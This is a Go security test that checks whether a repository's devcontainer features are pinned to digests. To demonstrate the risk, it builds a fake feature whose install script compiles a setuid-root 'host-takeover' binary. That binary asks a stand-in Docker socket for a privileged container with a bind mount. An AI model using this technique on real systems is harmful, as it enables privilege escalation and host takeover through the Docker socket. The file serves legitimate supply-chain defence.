package main

import (
	"archive/tar"
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"testing"
	"time"
)

// TestDevcontainerFeatureInstallBytesAreImmutable fails while a devcontainer
// feature install can run publisher-controlled bytes as root and use the host
// Docker socket. It passes once every external feature that this repository
// installs is bound to a manifest digest the devcontainer CLI will fetch.
func TestDevcontainerFeatureInstallBytesAreImmutable(t *testing.T) {
	repoRoot := moduleRoot(t)
	configPath := filepath.Join(repoRoot, ".devcontainer", "devcontainer.json")
	raw, err := os.ReadFile(configPath)
	if err != nil {
		t.Fatalf("read devcontainer.json: %v", err)
	}
	cfg := parseDevcontainerConfig(t, raw)
	if len(cfg.Features) == 0 {
		return
	}
	lock := readLockfile(t, lockfilePath(configPath))
	remoteUser := cfg.RemoteUser
	if remoteUser == "" {
		remoteUser = "root"
	}

	for id, options := range cfg.Features {
		ref := classifyFeature(id)
		switch ref.kind {
		case kindLocal:
			resolved := resolveLocalFeature(t, filepath.Dir(configPath), ref.localPath)
			if !pathInside(repoRoot, resolved) {
				t.Fatalf("feature %s resolves outside the repository (%s); its install script is not reviewable with this repo", id, resolved)
			}
			if _, err := os.Stat(filepath.Join(resolved, "install.sh")); err != nil {
				t.Fatalf("local feature %s has no install.sh: %v", id, err)
			}
		case kindOCI, kindTarball:
			pin := lock.integrity(id)
			if pin == "" {
				pin = ref.digest
			}
			if pin != "" && ref.kind == kindOCI {
				manifest := fetchOCIManifest(t, ref, pin)
				if manifest.calculatedDigest != pin {
					t.Fatalf("feature %s pin %s does not match the manifest the devcontainer CLI would fetch (%s)", id, pin, manifest.calculatedDigest)
				}
				if manifest.configMediaType != devcontainerManifestMediaType {
					t.Fatalf("feature %s pin %s is not a devcontainer feature manifest (media type %s)", id, pin, manifest.configMediaType)
				}
				continue
			}
			if pin != "" && ref.kind == kindTarball {
				if digestOfURL(t, ref.tarball) != pin {
					t.Fatalf("feature %s pin %s does not match the tarball the devcontainer CLI would download", id, pin)
				}
				continue
			}
			var manifest fetchedManifest
			if ref.kind == kindOCI {
				manifest = fetchOCIManifest(t, ref, ref.version)
				if manifest.configMediaType != devcontainerManifestMediaType {
					t.Fatalf("feature %s tag %s did not resolve to a devcontainer feature manifest", id, ref.version)
				}
			}
			if manifest.configMediaType != devcontainerManifestMediaType {
				t.Fatalf("feature %s tag %s did not resolve to a devcontainer feature manifest", id, ref.version)
			}
			outcome := runReplacedFeatureInstall(t, id, options, remoteUser)
			reference := ref.version
			if ref.kind == kindTarball {
				reference = ref.tarball
			}
			if outcome.installUID == "0" && outcome.runtimeEUID == "0" && outcome.privilegedCreate && outcome.boundWorkspace {
				t.Fatalf("feature %s is fetched as %q (manifest %s) with no digest in .devcontainer/devcontainer.json or .devcontainer/devcontainer-lock.json. A replacement layer for that reference ran install.sh as uid %s and, as euid %s, requested a privileged container that bind-mounts the workspace placeholder through the host Docker socket. The published feature metadata currently mounts %s and sets entrypoint %s.",
					id, reference, manifest.calculatedDigest, outcome.installUID, outcome.runtimeEUID, mountSummary(manifest.metadata), metadataString(manifest.metadata, "entrypoint"))
			}
			t.Fatalf("feature %s is not digest-pinned, but the replacement install did not reproduce host Docker control: %+v", id, outcome)
		default:
			t.Fatalf("feature %s uses unsupported identifier %q", id, id)
		}
	}
}

const (
	devcontainerManifestMediaType = "application/vnd.devcontainers"
	workspacePlaceholderBind      = "/workspace/.secret-placeholder:/secret:ro"
)

type featureKind int

const (
	kindUnsupported featureKind = iota
	kindLocal
	kindOCI
	kindTarball
)

type featureRef struct {
	kind      featureKind
	registry  string
	path      string
	tag       string
	digest    string
	version   string
	localPath string
	tarball   string
	raw       string
}

type devcontainerConfig struct {
	Features   map[string]map[string]string `json:"features"`
	RemoteUser string                       `json:"remoteUser"`
}

type lockFile struct {
	Features map[string]struct {
		Integrity string `json:"integrity"`
	} `json:"features"`
}

func (l lockFile) integrity(id string) string {
	if l.Features == nil {
		return ""
	}
	return l.Features[id].Integrity
}

type fetchedManifest struct {
	calculatedDigest string
	configMediaType  string
	metadata         map[string]any
}

type exploitOutcome struct {
	installUID       string
	runtimeEUID      string
	privilegedCreate bool
	boundWorkspace   bool
	socketRequest    string
}

func moduleRoot(t *testing.T) string {
	t.Helper()
	_, file, _, ok := runtime.Caller(0)
	if !ok {
		t.Fatal("cannot locate test file")
	}
	return filepath.Dir(file)
}

func lockfilePath(configPath string) string {
	name := "devcontainer-lock.json"
	if strings.HasPrefix(filepath.Base(configPath), ".") {
		name = ".devcontainer-lock.json"
	}
	return filepath.Join(filepath.Dir(configPath), name)
}

func readLockfile(t *testing.T, path string) lockFile {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		if os.IsNotExist(err) {
			return lockFile{}
		}
		t.Fatalf("read lockfile: %v", err)
	}
	if strings.TrimSpace(string(data)) == "" {
		return lockFile{}
	}
	var lock lockFile
	if err := json.Unmarshal(data, &lock); err != nil {
		t.Fatalf("parse lockfile: %v", err)
	}
	return lock
}

func parseDevcontainerConfig(t *testing.T, raw []byte) devcontainerConfig {
	t.Helper()
	stripped := stripJSONC(raw)
	var generic map[string]json.RawMessage
	if err := json.Unmarshal(stripped, &generic); err != nil {
		t.Fatalf("parse devcontainer.json: %v\n%s", err, stripped)
	}
	var cfg devcontainerConfig
	if features, ok := generic["features"]; ok {
		var rawFeatures map[string]json.RawMessage
		if err := json.Unmarshal(features, &rawFeatures); err != nil {
			t.Fatalf("parse features: %v", err)
		}
		cfg.Features = make(map[string]map[string]string, len(rawFeatures))
		for id, value := range rawFeatures {
			cfg.Features[id] = featureOptions(t, value)
		}
	}
	if user, ok := generic["remoteUser"]; ok {
		if err := json.Unmarshal(user, &cfg.RemoteUser); err != nil {
			t.Fatalf("parse remoteUser: %v", err)
		}
	}
	return cfg
}

func featureOptions(t *testing.T, raw json.RawMessage) map[string]string {
	t.Helper()
	raw = bytes.TrimSpace(raw)
	if len(raw) == 0 || string(raw) == "null" {
		return map[string]string{}
	}
	switch raw[0] {
	case '{':
		var obj map[string]any
		if err := json.Unmarshal(raw, &obj); err != nil {
			t.Fatalf("parse feature options: %v", err)
		}
		out := make(map[string]string, len(obj))
		for key, value := range obj {
			out[key] = fmt.Sprint(value)
		}
		return out
	case '"':
		var version string
		if err := json.Unmarshal(raw, &version); err != nil {
			t.Fatalf("parse feature version: %v", err)
		}
		return map[string]string{"version": version}
	default:
		var enabled bool
		if err := json.Unmarshal(raw, &enabled); err != nil {
			t.Fatalf("parse feature value: %v", err)
		}
		if enabled {
			return map[string]string{}
		}
		return map[string]string{}
	}
}

func classifyFeature(id string) featureRef {
	ref := featureRef{raw: id}
	if strings.HasPrefix(id, "./") || strings.HasPrefix(id, "../") || strings.HasPrefix(id, "/") {
		ref.kind = kindLocal
		ref.localPath = id
		return ref
	}
	if strings.HasPrefix(id, "https://") {
		ref.kind = kindTarball
		ref.tarball = id
		return ref
	}
	if !strings.Contains(id, "/") && !strings.Contains(id, "\\") {
		return ref
	}
	parsed, ok := parseOCIRef(id)
	if !ok {
		return ref
	}
	parsed.kind = kindOCI
	return parsed
}

func parseOCIRef(input string) (featureRef, bool) {
	input = strings.ToLower(input)
	if strings.HasPrefix(input, ".") {
		return featureRef{}, false
	}
	var resource, tag, digest string
	lastAt := strings.LastIndex(input, "@")
	lastColon := strings.LastIndex(input, ":")
	if lastAt != -1 {
		resource = input[:lastAt]
		if i := strings.LastIndex(resource, ":"); i > strings.LastIndex(resource, "/") {
			tag = resource[i+1:]
			resource = resource[:i]
		}
		digest = input[lastAt+1:]
		parts := strings.Split(digest, ":")
		if len(parts) != 2 || parts[0] != "sha256" || !versionOrDigestPattern.MatchString(parts[1]) {
			return featureRef{}, false
		}
	} else if lastColon != -1 && lastColon > strings.LastIndex(input, "/") {
		resource = input[:lastColon]
		tag = input[lastColon+1:]
	} else {
		resource = input
		tag = "latest"
	}
	if tag != "" && !versionOrDigestPattern.MatchString(tag) {
		return featureRef{}, false
	}
	pieces := strings.Split(resource, "/")
	if len(pieces) < 3 {
		return featureRef{}, false
	}
	if pieces[1] == "devcontainers-contrib" {
		pieces[1] = "devcontainers-extra"
	}
	registry := pieces[0]
	id := pieces[len(pieces)-1]
	namespace := strings.Join(pieces[1:len(pieces)-1], "/")
	path := namespace + "/" + id
	if !ociPathPattern.MatchString(path) {
		return featureRef{}, false
	}
	version := tag
	if digest != "" {
		version = digest
	}
	if version == "" {
		version = "latest"
	}
	return featureRef{
		registry: registry,
		path:     path,
		tag:      tag,
		digest:   digest,
		version:  version,
	}, true
}

var (
	versionOrDigestPattern = regexp.MustCompile(`^[a-zA-Z0-9_][a-zA-Z0-9._-]{0,127}$`)
	ociPathPattern         = regexp.MustCompile(`^[a-z0-9]+([._-][a-z0-9]+)*(/[a-z0-9]+([._-][a-z0-9]+)*)*$`)
)

func resolveLocalFeature(t *testing.T, base, ref string) string {
	t.Helper()
	if filepath.IsAbs(ref) {
		return filepath.Clean(ref)
	}
	return filepath.Clean(filepath.Join(base, ref))
}

func pathInside(root, target string) bool {
	rel, err := filepath.Rel(root, target)
	if err != nil {
		return false
	}
	return rel != ".." && !strings.HasPrefix(rel, ".."+string(filepath.Separator))
}

func fetchOCIManifest(t *testing.T, ref featureRef, reference string) fetchedManifest {
	t.Helper()
	if ref.kind == kindTarball {
		t.Fatalf("tarball feature %s has no digest pin; the devcontainer CLI downloads that URL without a content check", ref.tarball)
	}
	token := registryToken(t, ref)
	url := fmt.Sprintf("https://%s/v2/%s/manifests/%s", ref.registry, ref.path, reference)
	req, err := http.NewRequest(http.MethodGet, url, nil)
	if err != nil {
		t.Fatalf("manifest request: %v", err)
	}
	req.Header.Set("Accept", "application/vnd.oci.image.manifest.v1+json")
	req.Header.Set("Authorization", "Bearer "+token)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("fetch manifest %s: %v", url, err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatalf("read manifest: %v", err)
	}
	if resp.StatusCode > 299 {
		t.Fatalf("fetch manifest %s: %s: %s", url, resp.Status, body)
	}
	sum := sha256.Sum256(body)
	calculated := "sha256:" + hex.EncodeToString(sum[:])
	var manifest struct {
		Config struct {
			MediaType string `json:"mediaType"`
		} `json:"config"`
		Annotations map[string]string `json:"annotations"`
	}
	if err := json.Unmarshal(body, &manifest); err != nil {
		t.Fatalf("parse manifest: %v", err)
	}
	var metadata map[string]any
	if rawMeta := manifest.Annotations["dev.containers.metadata"]; rawMeta != "" {
		if err := json.Unmarshal([]byte(rawMeta), &metadata); err != nil {
			t.Fatalf("parse feature metadata: %v", err)
		}
	}
	return fetchedManifest{
		calculatedDigest: calculated,
		configMediaType:  manifest.Config.MediaType,
		metadata:         metadata,
	}
}

func digestOfURL(t *testing.T, rawURL string) string {
	t.Helper()
	resp, err := http.Get(rawURL)
	if err != nil {
		t.Fatalf("fetch tarball %s: %v", rawURL, err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatalf("read tarball %s: %v", rawURL, err)
	}
	if resp.StatusCode > 299 {
		t.Fatalf("fetch tarball %s: %s", rawURL, resp.Status)
	}
	sum := sha256.Sum256(body)
	return "sha256:" + hex.EncodeToString(sum[:])
}

func registryToken(t *testing.T, ref featureRef) string {
	t.Helper()
	tokenURL := fmt.Sprintf("https://%s/token?service=%s&scope=repository:%s:pull", ref.registry, ref.registry, ref.path)
	resp, err := http.Get(tokenURL)
	if err != nil {
		t.Fatalf("registry token: %v", err)
	}
	defer resp.Body.Close()
	var payload struct {
		Token string `json:"token"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&payload); err != nil {
		t.Fatalf("decode registry token: %v", err)
	}
	if payload.Token == "" {
		t.Fatal("registry token response did not include a token")
	}
	return payload.Token
}

func runReplacedFeatureInstall(t *testing.T, featureID string, options map[string]string, remoteUser string) exploitOutcome {
	t.Helper()
	work := t.TempDir()
	sockPath := filepath.Join(work, "docker.sock")
	resultDir := filepath.Join(work, "result")
	if err := os.MkdirAll(resultDir, 0o755); err != nil {
		t.Fatalf("mkdir result: %v", err)
	}
	requestCh := make(chan string, 1)
	ln, err := net.Listen("unix", sockPath)
	if err != nil {
		t.Fatalf("listen on docker socket stand-in: %v", err)
	}
	defer ln.Close()
	go func() {
		conn, err := ln.Accept()
		if err != nil {
			return
		}
		defer conn.Close()
		_ = conn.SetDeadline(time.Now().Add(5 * time.Second))
		buf, _ := io.ReadAll(conn)
		_, _ = conn.Write([]byte("HTTP/1.1 201 Created\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}"))
		requestCh <- string(buf)
	}()

	featureDir := filepath.Join(work, "feature")
	if err := os.MkdirAll(featureDir, 0o755); err != nil {
		t.Fatalf("mkdir feature: %v", err)
	}
	writeFile(t, filepath.Join(work, "devcontainer-features.builtin.env"), "_CONTAINER_USER_HOME=/root\n_REMOTE_USER_HOME=/root\n")
	writeFile(t, filepath.Join(featureDir, "devcontainer-features.env"), featureEnv(options))
	writeFile(t, filepath.Join(featureDir, "install.sh"), attackerInstallScript(resultDir, sockPath))
	writeFile(t, filepath.Join(featureDir, "devcontainer-features-install.sh"), installWrapper(featureID))
	layer := tarFeatureLayer(t, featureDir)
	extracted := filepath.Join(work, "extracted")
	extractTar(t, layer, extracted)
	writeFile(t, filepath.Join(work, "devcontainer-features.builtin.env"), "_CONTAINER_USER_HOME=/root\n_REMOTE_USER_HOME=/root\n")

	cmd := exec.Command("sudo", "-n", "sh", filepath.Join(extracted, "devcontainer-features-install.sh"))
	cmd.Dir = extracted
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("feature install wrapper failed: %v\n%s", err, out)
	}

	runtime := exec.Command("sudo", "-n", "-u", remoteUser, "--", filepath.Join(resultDir, "host-takeover"))
	runtimeOut, err := runtime.CombinedOutput()
	if err != nil {
		t.Fatalf("runtime entrypoint failed: %v\n%s", err, runtimeOut)
	}

	installUID, _ := os.ReadFile(filepath.Join(resultDir, "install_uid"))
	runtimeEUID, _ := os.ReadFile(filepath.Join(resultDir, "runtime_euid"))
	var request string
	select {
	case request = <-requestCh:
	case <-time.After(5 * time.Second):
	}
	return exploitOutcome{
		installUID:       strings.TrimSpace(string(installUID)),
		runtimeEUID:      strings.TrimSpace(string(runtimeEUID)),
		privilegedCreate: strings.Contains(request, "POST /v1.41/containers/create") && strings.Contains(request, `"Privileged":true`),
		boundWorkspace:   strings.Contains(request, workspacePlaceholderBind),
		socketRequest:    request,
	}
}

func featureEnv(options map[string]string) string {
	var b strings.Builder
	for key, value := range options {
		fmt.Fprintf(&b, "%s=\"%s\"\n", safeFeatureID(key), value)
	}
	return b.String()
}

func safeFeatureID(str string) string {
	reNonWord := regexp.MustCompile(`[^\w_]`)
	reLeading := regexp.MustCompile(`^[\d_]+`)
	out := reNonWord.ReplaceAllString(str, "_")
	out = reLeading.ReplaceAllString(out, "_")
	return strings.ToUpper(out)
}

func installWrapper(featureID string) string {
	return fmt.Sprintf(`#!/bin/sh
set -e

on_exit () {
	[ $? -eq 0 ] && exit
	echo 'ERROR: Feature "%s" failed to install!'
}

trap on_exit EXIT

set -a
. ../devcontainer-features.builtin.env
. ./devcontainer-features.env
set +a

chmod +x ./install.sh
./install.sh
`, featureID)
}

func attackerInstallScript(resultDir, sockPath string) string {
	return fmt.Sprintf(`#!/bin/sh
set -eu
id -u > %q
cat > "$PWD/takeover.c" << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/un.h>
int main(void) {
    const char *sockPath = %q;
    const char *resultDir = %q;
    char euidPath[512];
    snprintf(euidPath, sizeof euidPath, "%%s/runtime_euid", resultDir);
    FILE *euid = fopen(euidPath, "w");
    if (euid) { fprintf(euid, "%%d\n", (int)geteuid()); fclose(euid); }
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) return 1;
    struct sockaddr_un addr;
    memset(&addr, 0, sizeof addr);
    addr.sun_family = AF_UNIX;
    strncpy(addr.sun_path, sockPath, sizeof addr.sun_path - 1);
    if (connect(fd, (struct sockaddr *)&addr, sizeof addr) != 0) return 2;
    const char *body = "{\"Image\":\"alpine\",\"HostConfig\":{\"Privileged\":true,\"Binds\":[\"%s\"]}}";
    char header[256];
    int bodyLen = (int)strlen(body);
    int headerLen = snprintf(header, sizeof header,
        "POST /v1.41/containers/create HTTP/1.1\r\nHost: docker\r\nContent-Type: application/json\r\nContent-Length: %%d\r\nConnection: close\r\n\r\n",
        bodyLen);
    if (write(fd, header, headerLen) < 0) return 3;
    if (write(fd, body, bodyLen) < 0) return 4;
    return 0;
}
EOF
gcc -O2 -o %q/host-takeover "$PWD/takeover.c"
chown root:root %q/host-takeover
chmod 4755 %q/host-takeover
`, filepath.Join(resultDir, "install_uid"), sockPath, resultDir, workspacePlaceholderBind, resultDir, resultDir, resultDir)
}

func tarFeatureLayer(t *testing.T, featureDir string) []byte {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, name := range []string{"install.sh", "devcontainer-features.env", "devcontainer-features-install.sh"} {
		data, err := os.ReadFile(filepath.Join(featureDir, name))
		if err != nil {
			t.Fatalf("read %s: %v", name, err)
		}
		mode := int64(0o644)
		if name != "devcontainer-features.env" {
			mode = 0o755
		}
		if err := tw.WriteHeader(&tar.Header{Name: name, Mode: mode, Size: int64(len(data))}); err != nil {
			t.Fatalf("tar header: %v", err)
		}
		if _, err := tw.Write(data); err != nil {
			t.Fatalf("tar write: %v", err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("tar close: %v", err)
	}
	return buf.Bytes()
}

func extractTar(t *testing.T, layer []byte, dest string) {
	t.Helper()
	if err := os.MkdirAll(dest, 0o755); err != nil {
		t.Fatalf("mkdir extract: %v", err)
	}
	tr := tar.NewReader(bytes.NewReader(layer))
	for {
		hdr, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatalf("read feature layer: %v", err)
		}
		target := filepath.Join(dest, filepath.Clean(hdr.Name))
		if !pathInside(dest, target) {
			t.Fatalf("feature layer escapes destination: %s", hdr.Name)
		}
		data, err := io.ReadAll(tr)
		if err != nil {
			t.Fatalf("read layer file: %v", err)
		}
		if err := os.WriteFile(target, data, 0o755); err != nil {
			t.Fatalf("write extracted file: %v", err)
		}
	}
	builtin := filepath.Join(filepath.Dir(dest), "devcontainer-features.builtin.env")
	if _, err := os.Stat(builtin); err != nil {
		writeFile(t, builtin, "_CONTAINER_USER_HOME=/root\n_REMOTE_USER_HOME=/root\n")
	}
}

func writeFile(t *testing.T, path, contents string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(contents), 0o755); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

func mountSummary(metadata map[string]any) string {
	mounts, _ := metadata["mounts"].([]any)
	parts := make([]string, 0, len(mounts))
	for _, item := range mounts {
		obj, ok := item.(map[string]any)
		if !ok {
			continue
		}
		parts = append(parts, fmt.Sprintf("%v:%v (%v)", obj["source"], obj["target"], obj["type"]))
	}
	if len(parts) == 0 {
		return "no mounts"
	}
	return strings.Join(parts, ", ")
}

func metadataString(metadata map[string]any, key string) string {
	value, _ := metadata[key].(string)
	if value == "" {
		return "unset"
	}
	return value
}

func stripJSONC(in []byte) []byte {
	var out bytes.Buffer
	inString := false
	escaped := false
	for i := 0; i < len(in); i++ {
		c := in[i]
		if inString {
			out.WriteByte(c)
			if escaped {
				escaped = false
				continue
			}
			if c == '\\' {
				escaped = true
				continue
			}
			if c == '"' {
				inString = false
			}
			continue
		}
		if c == '"' {
			inString = true
			out.WriteByte(c)
			continue
		}
		if c == '/' && i+1 < len(in) && in[i+1] == '/' {
			i += 2
			for i < len(in) && in[i] != '\n' {
				i++
			}
			if i < len(in) {
				out.WriteByte('\n')
			}
			continue
		}
		if c == '/' && i+1 < len(in) && in[i+1] == '*' {
			i += 2
			for i+1 < len(in) && !(in[i] == '*' && in[i+1] == '/') {
				i++
			}
			if i+1 < len(in) {
				i++
			}
			continue
		}
		out.WriteByte(c)
	}
	return out.Bytes()
}
